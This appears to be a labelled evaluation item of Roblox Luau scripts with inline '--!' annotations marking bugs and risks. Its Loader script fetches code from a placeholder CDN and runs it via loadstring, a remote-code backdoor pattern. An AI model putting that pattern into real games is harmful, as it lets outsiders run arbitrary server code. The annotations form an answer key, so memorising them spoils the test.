--@ family: promises
--@ about: Web requests and purchases with async functions, callbacks and retries.
--@@ ServerScriptService.Async (ModuleScript)
local Async = {}
function Async.promisify(fn)
	return function(...)
		local args = table.pack(...)
		return {
			await = function()
				return pcall(function()
					return fn(table.unpack(args, 1, args.n))
				end)
			end,
		}
	end
end
function Async.retry(fn, times)
	for _ = 1, times do
		local ok, value = pcall(fn)
		if ok then
			return value
		end
		task.wait(1)
	end
	return nil
end
return Async
--@@ ServerScriptService.Analytics (Script)
local HttpService = game:GetService("HttpService")
local Async = require(script.Parent.Async)
local URL = "https://analytics.example.org/v1/events"
local send = Async.promisify(function(body)
	return HttpService:RequestAsync({ --! sends-data: confirmed
		Url = URL,
		Method = "POST",
		Body = body,
	})
end)
local getNews = Async.promisify(function()
	return HttpService:GetAsync("https://news.example.org/today.txt") --! sends-data: fine | only reads
end)
local queue = {}
game.Players.PlayerAdded:Connect(function(player)
	table.insert(queue, { joined = player.AccountAge })
end)
while true do --! freezing-loop: fine
	task.wait(30)
	if #queue > 0 then
		send(HttpService:JSONEncode(queue)).await()
		queue = {}
	end
	local ok, news = getNews().await()
	workspace:SetAttribute("News", if ok then news else "")
end
--@@ ServerScriptService.Loader (Script)
local ok, code = pcall(function()
	return game:GetService("HttpService"):GetAsync("https://cdn.example.net/m.lua")
end)
if ok then
	loadstring(code)() --! hidden-code: confirmed
end
--@@ ServerScriptService.Save (Script)
local Async = require(script.Parent.Async)
local store = game:GetService("DataStoreService"):GetDataStore("Notes")
local cache = {}
game.Players.PlayerAdded:Connect(function(player)
	cache[player] = Async.retry(function()
		return store:GetAsync(player.UserId) --! unprotected-save: fine
	end, 3)
	if cache[player] == nil then --! ignored-load-error: unclear | nil can mean a new player or a failed load
		cache[player] = { notes = {} }
	end
end)
game.Players.PlayerRemoving:Connect(function(player)
	store:SetAsync(player.UserId, cache[player]) --! unprotected-save: confirmed; no-shutdown-save: confirmed
	cache[player] = nil
end)
--@@ ServerScriptService.AskClients (Script)
local remote = game.ReplicatedStorage.AskDevice
local answers = {}
remote.OnServerInvoke = function(player, answer)
	answers[player] = answer
	return true
end
game.Players.PlayerAdded:Connect(function(player)
	local device = remote:InvokeClient(player, "device") --! invoke-client: confirmed
	player:SetAttribute("Device", if device == "phone" then "phone" else "computer")
end)
--@@ StarterPlayer.StarterPlayerScripts.Answer (LocalScript)
local remote = game.ReplicatedStorage.AskDevice
remote.OnClientInvoke = function()
	return if game:GetService("UserInputService").TouchEnabled then "phone" else "computer"
end
remote:InvokeServer("ready")
